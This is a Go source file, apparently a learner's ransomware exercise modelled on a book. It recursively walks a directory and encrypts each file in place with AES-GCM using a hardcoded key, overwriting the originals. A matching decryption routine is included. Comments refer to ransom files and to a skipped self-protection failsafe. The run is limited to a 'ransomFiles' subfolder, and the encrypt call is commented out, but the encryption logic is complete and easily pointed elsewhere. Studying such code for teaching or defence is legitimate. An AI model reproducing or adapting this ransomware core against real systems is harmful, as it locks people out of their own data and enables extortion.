package main

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"fmt"
	"io/ioutil"
	"os"
	"path/filepath"
)
func Encrypt(plaintext []byte, key []byte) ([]byte, error) {
	block, err := aes.NewCipher(key)

	if err != nil {
		return nil, err
	}

	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return nil, err
	}
	nonce := make([]byte, gcm.NonceSize())

	_, err = rand.Read(nonce)

	if err != nil {
		return nil, err
	}

	ciphertext := gcm.Seal(nil, nonce, plaintext, nil)

	return append(nonce, ciphertext...), nil
}

func Decrypt(ciphertext []byte, key []byte) ([]byte, error) {
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}

	gcm, err := cipher.NewGCM(block)

	if err != nil {
		return nil, err
	}

	nonceSize := gcm.NonceSize()
	if len(ciphertext) < nonceSize {
		return nil, fmt.Errorf("ciphertext too short")
	}
	iv := ciphertext[:nonceSize]
	encryptedData := ciphertext[nonceSize:]
	plaintext, err := gcm.Open(nil, iv, encryptedData, nil)

	if err != nil {
		return nil, err
	}

	return plaintext, nil

}

func WriteToFile(filename string, content []byte) error {
	tmpFile := filename + ".tmp"
	err := ioutil.WriteFile(tmpFile, content, 0644)
	if err != nil {
		return err
	}
	return os.Rename(tmpFile, filename)
	
		
}

func DoEncrypt(currentDir string, key []byte) {
	err := filepath.Walk(currentDir, func(path string, info os.FileInfo, err error) error {
		
		if err != nil {
			return err
		}
		if info.IsDir() {
			return nil
		}

		fileContent, err := ioutil.ReadFile(path)

		if err != nil {
			return err
		}

		// the book implements a failsafe to ensure we dont encrypt our own program, however i skip this since I have defined a hardcoded folder for the ransom files

		encryptedContent, err := Encrypt(fileContent, key)
		if err != nil {
			return err
		}

		err = WriteToFile(path, encryptedContent)
		if err != nil {
			return err
		}

		fmt.Printf("File %s has been encrypted!\n", path)
		return nil
	})

	if err != nil {
		fmt.Println("Error encrypting files:", err)
		return 
	}

	fmt.Println("all files encrypted successfully!")
}

func DoDecrypt(currentDir string, key []byte) {
	err := filepath.Walk(currentDir, func(path string, info os.FileInfo, err error) error {
		
		if err != nil {
			return err
		}
		if info.IsDir() {
			return nil
		}


		fileContent, err := ioutil.ReadFile(path)

		if err != nil {
			return err
		}

		decryptedContent, err := Decrypt(fileContent, key)
		if err != nil {
			return err
		}

		err = WriteToFile(path, decryptedContent)
		if err != nil {
			return err
		}

		fmt.Printf("File %s has been decrypted!\n", path)
		return nil
	})

	if err != nil {
		fmt.Println("Error decrypting files:", err)
		return 
	}

	fmt.Println("all files decrypted successfully!")
}


func main() {
	key := []byte("01234567890123456789012345678901")
	currentDir, err := os.Getwd()

	if err != nil {
		fmt.Println("Error getting current directory:", err)
		return
	}
	// append to custom folder to ensure we dont break everything :)
	currentDir += "/ransomFiles" 
	//fmt.Println("DEBUG! currentDir with ransom folder appended:", currentDir, "key so compiler is happy:", key)
	//DoEncrypt(currentDir, key)
	DoDecrypt(currentDir, key)
}